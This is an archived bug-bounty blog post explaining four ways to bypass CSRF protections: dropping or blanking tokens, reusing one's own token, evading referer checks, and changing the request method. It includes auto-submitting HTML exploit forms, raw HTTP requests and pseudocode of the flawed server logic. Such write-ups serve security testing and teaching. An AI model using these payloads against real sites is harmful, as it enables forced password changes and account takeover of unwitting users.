# Bypassing methods that I used to find CSRF vulnerabilities

- **Source URL:** https://anonysm.medium.com/bypassing-methods-that-i-used-to-find-csrf-vulnerabilities-b7dbf88cdb0a?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250512095453/https://anonysm.medium.com/bypassing-methods-that-i-used-to-find-csrf-vulnerabilities-b7dbf88cdb0a
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7047 (id 7047)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Bypassing methods that I used to find CSRF vulnerabilities

Hello folks,

This blog will expose some bypassing methods that I used to find CSRF vulnerabilities. Don’t use this informations for illegal purposes. Be Ethical!

Many frameworks have CSRF tokens built in, so often you can simply use your framework implementations. Besides Implementing CSRF tokens to ensure the authenticity of requests, another way of protecting against CSRF is with the SameSite cookies.

The Set-Cookie header allows you to use several optional flags to protect your user’s cookies, one of which is the SameSite flag. When the SameSite flag on a cookie is set to Strict, the client’s browser won’t send the cookie during cross-site requests:

Set-Cookie: PHPSESSID=xxxxxxxxxx; Max-Age:86000; Secure; HttpOnly; **SameSite=Strict.**


Using CSRF token in the header, Set Cookie flags, and Set Same-Origin, are used for preventing third-party site interactions related to vulnerabilities like CSRF, CORS and ClickJacking.

CSRF is very tough to find in current web technologies. Many security measures have been taken by companies to prevent CSRF attacks. Tradition CSRF not going to work nowadays. So CSRF is dead? nah. We have to know how to bypass the security measures that companies have. Let's get into the bypassing methods.

===============================================================

**Method 1:** Bypass CSRF Tokens by removing it

If the site implements CSRF protection via tokens, here are a few more things that you can try.

Just because a site uses CSRF tokens doesn’t mean it is validating them properly. If the site isn’t validating CSRF tokens in the right way, you can still achieve CSRF with a few modifications of your malicious HTML page.

First, try deleting the token parameter or sending a blank token parameter. For example, this will send the request without a csrf\_token parameter:

POST /password\_change

Host: email.example.com

Cookie: session\_cookie=YOUR\_SESSION\_COOKIE

(POST request body)

new\_password=abc123


You can generate this request with an HTML form like this:

\<html>

\<form method=”POST” action=”[https://email.example.com/password\_change](https://email.example.com/password_change)" id=”csrf-form”>

\<input type=”text” name=”new\_password” value=”abc123">

\<input type=’submit’ value=”Submit”>

\</form>

\<script>document.getElementById(“csrf-form”).submit();\</script>

\</html>


This next request will send a blank csrf\_token parameter:

POST /password\_change

Host: email.example.com

Cookie: session\_cookie=YOUR\_SESSION\_COOKIE

(POST request body)

new\_password=abc123&csrf\_token=


You can generate a payload like this by using an HTML form like the

following:

\<html>

\<form method=”POST” action=”[https://email.example.com/password\_change](https://email.example.com/password_change)" id”csrf-form”>

\<input type=”text” name=”new\_password” value=”abc123">

\<input type=”text” name=”csrf\_token” value=””>

\<input type=’submit’ value=”Submit”>

\</form>

\<script>document.getElementById(“csrf-form”).submit();\</script>

\</html


Deleting the token parameter or sending a blank token often works because of a common application logic mistake. Applications sometimes

check the validity of the token only if the token exists, or if the token parameter is not blank. The code for an insecure application’s validation

mechanism might look roughly like this:

def validate\_token():

1 if (request.csrf\_token == session.csrf\_token):

pass

else:

2 throw\_error(“CSRF token incorrect. Request rejected.”)

\[…\]

def process\_state\_changing\_action():

if request.csrf\_token:

validate\_token()

3 execute\_action()


This fragment of Python code first checks whether the CSRF token

exists

1. If it exists, the code will proceed to validate the token. If the token is valid, the code will continue. If the token is invalid, the code will stop the execution and produce an error
2. On the other hand, if the token does not exist, the code will skip validation and jump to executing the action right away
3. In this case, sending a request without the token, or a blank value as
the token, may mean the server won’t attempt to validate the token at all.

===============================================================

# Method 2: Bypassing CSRF protections by using attacker session CSRF token

You can also try submitting the request with another session’s CSRF token. This works because some applications might check only whether the token

is valid, without confirming that it belongs to the current user. Let’s say the

victim’s token is 871caef0757a4ac9691aceb9aad8b65b, and yours is YOUR\_TOKEN.

Even though it’s hard to get the victim’s token, you can obtain your own token easily, so try providing your own token in the place of the legitimate token. You can also create another test account to generate tokens if you don’t want to use your own tokens. For example, your exploit code might look like this:

POST /password\_change

Host: email.example.com

Cookie: session\_cookie=YOUR\_SESSION\_COOKIE

(POST request body)

new\_password=abc123&csrf\_token=YOUR\_TOKEN


The faulty application logic might look something like this:

def validate\_token():

if request.csrf\_token:

1 if (request.csrf\_token in valid\_csrf\_tokens):

pass

else:

throw\_error(“CSRF token incorrect. Request rejected.”)

\[…\]

def process\_state\_changing\_action():

validate\_token()

2 execute\_action()


The Python code here first validates the CSRF token. If the token is in

a list of current valid tokens

1, execution continues, and the state-changing

action is executed

2\. Otherwise, an error is generated and execution halts.

If this is the case, you can insert your own CSRF token into the malicious

request!

===============================================================

# Method 3: Bypass CSRF Referer Header Check

What if your target site isn’t using CSRF tokens but checking the referer

header instead? The server might verify that the referer header sent with

the state-changing request is a part of the website’s allowlisted domains. If it is, the site would execute the request. Otherwise, it would deem the request to be fake and reject it. What can you do to bypass this type of protection?

First, you can try to remove the referer header. Like sending a blank

token, sometimes all you need to do to bypass a referer check is to not send

a referer at all. To remove the referer header, add a \<meta> tag to the page

hosting your request form:

\<html>

**\<meta name=”referrer” content=”no-referrer”>**

\<form method=”POST” action=”[https://email.example.com/password\_change](https://email.example.com/password_change)" id=”csrf-form”>

\<input type=”text” name=”new\_password” value=”abc123">

\<input type=’submit’ value=”Submit”>

\</form>

\<script>document.getElementById(“csrf-form”).submit();\</script>

\</html>


This particular \<meta> tag tells the browser to not include a referer header in the resulting HTTP request. The faulty application logic might look like this:

def validate\_referer():

if (request.referer in allowlisted\_domains):

pass

else:

throw\_error(“Referer incorrect. Request rejected.”)

\[…\]

def process\_state\_changing\_action():

if request.referer:

validate\_referer()

execute\_action()


Since the application validates the referer header only if it exists, you’ve

successfully bypassed the website’s CSRF protection just by making the victim’s browser omit the referer header! You can also try to bypass the logic check used to validate the referer URL. Let’s say the application looks for the string “example.com” in the referer URL, and if the referer URL contains that string, the application treats the request as legitimate. Otherwise, it rejects the request:

def validate\_referer():

if request.referer:

if (“example.com” in request.referer):

pass

else:

throw\_error(“Referer incorrect. Request rejected.”)

\[…\]

def process\_state\_changing\_action():

validate\_referer()

execute\_action()


In this case, you can bypass the referer check by placing the victim

domain name in the referer URL as a subdomain. You can achieve this by

creating a subdomain named after the victim’s domain, and then hosting

the malicious HTML on that subdomain. Your request would look like this:

POST /password\_change

Host: email.example.com

Cookie: session\_cookie=YOUR\_SESSION\_COOKIE;

Referer: example.com.attacker.com

(POST request body)

new\_password=abc123


You can also try placing the victim domain name in the referer URL as

a pathname. You can do so by creating a file with the name of the target’s

domain and hosting your HTML page there:

POST /password\_change

Host: email.example.com

Cookie: session\_cookie=YOUR\_SESSION\_COOKIE;

Referer: attacker.com/example.com170 Chapter 9

(POST request body)

new\_password=abc123


After you’ve uploaded your HTML page at the correct location, load

that page and see if the state-changing action was executed.

===============================================================

# **Method 4: Change The Request Method**

Sometimes sites will accept multiple request methods for the same endpoint, but protection might not be in place for each of those methods. By changing the request method, you might be able to get the action executed without encountering CSRF protection.

For example, say the POST request of the password-change endpoint is

protected by a CSRF token, like this:

POST /password\_change

Host: email.example.com

Cookie: session\_cookie=YOUR\_SESSION\_COOKIE

(POST request body)

new\_password=abc123&csrf\_token=871caef0757a4ac9691aceb9aad8b65b


You can try to send the same request as a GET request and see if you

can get away with not providing a CSRF token:

GET /password\_change?new\_password=abc123

Host: email.example.com

Cookie: session\_cookie=YOUR\_SESSION\_COOKIE


In this case, your malicious HTML page could simply look like this:

\<html>

\<img src=”[https://email.example.com/password\_change?new\_password=abc123](https://email.example.com/password_change?new_password=abc123)"/>

\</html>


The HTML \<img> tag loads images from external sources. It will send a

GET request to the URL specified in its src attribute.

If the password change occurs after you load this HTML page, you can

confirm that the endpoint is vulnerable to CSRF via a GET request. On the

other hand, if the original action normally uses a GET request, you can try

converting it into a POST request instead.
